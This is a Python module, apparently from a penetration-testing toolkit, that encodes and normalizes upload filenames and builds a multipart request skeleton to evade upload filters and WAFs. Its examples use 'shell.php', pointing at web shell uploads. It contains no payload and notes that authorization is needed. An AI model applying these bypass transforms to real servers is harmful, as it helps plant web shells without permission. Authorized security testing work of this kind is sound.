"""I · Transport/filename encoding variants and boundary-shape skeletons."""

from __future__ import annotations

import base64
import unicodedata
from dataclasses import replace
from urllib.parse import quote

from ..core.model import UploadPayload, UploadTransform
from ..core.utils import append_notes
from .base import ALL_PARSERS, make_transform

CATEGORY = "encoding"

_BOUNDARY_TEMPLATE = """POST {TARGET_PATH} HTTP/1.1
Host: {TARGET_HOST}
Content-Type: multipart/form-data; boundary="----uploadBoundary{TOKEN}"

------uploadBoundary{TOKEN}
Content-Disposition: form-data; name="file"; filename="{FILENAME}"
Content-Type: {CONTENT_TYPE}

{MAGIC}{CONTENT_TEMPLATE}
------uploadBoundary{TOKEN}--"""


def _url_encode(payload: UploadPayload) -> UploadPayload:
    return replace(payload, filename=quote(payload.filename, safe=""))


def _double_url_encode(payload: UploadPayload) -> UploadPayload:
    once = quote(payload.filename, safe="")
    return replace(payload, filename=quote(once, safe=""))


def _unicode_normalize(payload: UploadPayload) -> UploadPayload:
    normalized = unicodedata.normalize("NFKC", payload.filename)
    note = "Unicode NFKC 归一化"
    if normalized == payload.filename:
        note += "（当前输入已等价，无可见变化）"
    return replace(
        payload,
        filename=normalized,
        notes=append_notes(payload.notes, note),
    )


def _filename_base64(payload: UploadPayload) -> UploadPayload:
    encoded = base64.urlsafe_b64encode(payload.filename.encode("utf-8")).decode("ascii")
    return replace(
        payload,
        filename=encoded,
        notes=append_notes(
            payload.notes,
            "文件名 Base64（仅适用于应用层会解码文件名的场景，不保证被服务器接受）",
        ),
    )


def _boundary_variation(payload: UploadPayload) -> UploadPayload:
    return replace(
        payload,
        request_template=_BOUNDARY_TEMPLATE,
        notes=append_notes(payload.notes, "multipart 边界命名变异骨架：boundary 使用 {TOKEN} 占位"),
    )


TRANSFORMS: list[UploadTransform] = [
    make_transform(
        id="enc_filename_url",
        name="文件名 URL 编码",
        category=CATEGORY,
        description="对文件名执行一次 URL 百分号编码，观察传输层解码与 WAF 检查的顺序差异。",
        applicable_when=["filename_regex_block", "waf_regex_php", "upload_path_controlled"],
        parser_scope=ALL_PARSERS,
        fn=_url_encode,
        example="shell.php → shell%2Ephp",
        risk_note="应用若在读取文件名后解码，可能看到与过滤器不同的字符串；不保证生效。",
    ),
    make_transform(
        id="enc_filename_double_url",
        name="文件名双 URL 编码",
        category=CATEGORY,
        description="对文件名编码两次，用于讨论两次解码层之间的差异。",
        applicable_when=["filename_regex_block", "waf_regex_php"],
        parser_scope=ALL_PARSERS,
        fn=_double_url_encode,
        example="shell.php → shell%252Ephp",
        risk_note="只有存在两层独立解码时才可能出现差异；多数服务器只解码一层。",
    ),
    make_transform(
        id="enc_unicode_normalize",
        name="Unicode NFKC 归一化",
        category=CATEGORY,
        description="对文件名执行 Unicode NFKC 规范化，将兼容字符/全角形式折叠为 ASCII 形式。",
        applicable_when=["filename_regex_block", "filename_sanitized", "waf_regex_php"],
        parser_scope=ALL_PARSERS,
        fn=_unicode_normalize,
        example="shell．php → shell.php（示例输入为全角点）",
        risk_note="规范化在过滤前还是过滤后应用决定结果；不改变不存在兼容字符的 ASCII 文件名。",
    ),
    make_transform(
        id="enc_filename_base64",
        name="文件名 Base64（应用层场景）",
        category=CATEGORY,
        description="把整个文件名转为 URL-safe Base64 字符串；仅在应用会解码文件名的场景有意义。",
        applicable_when=["filename_regex_block", "waf_regex_php"],
        parser_scope=ALL_PARSERS,
        fn=_filename_base64,
        example="shell.php → c2hlbGwucGhw",
        risk_note="服务器通常把 Base64 当作字面文件名，不会还原扩展名；仅作应用层桥接示意。",
    ),
    make_transform(
        id="enc_multipart_boundary",
        name="multipart 边界变异",
        category=CATEGORY,
        description="生成自定义 boundary 命名骨架，保留 {TOKEN}/{CONTENT_TEMPLATE}/{PAYLOAD} 占位。",
        applicable_when=["waf_regex_content", "content_type_only"],
        parser_scope=ALL_PARSERS,
        fn=_boundary_variation,
        example="boundary=----uploadBoundary{TOKEN}",
        risk_note="边界必须与正文一致才会被解析；真实请求构造需在授权环境完成。",
    ),
]
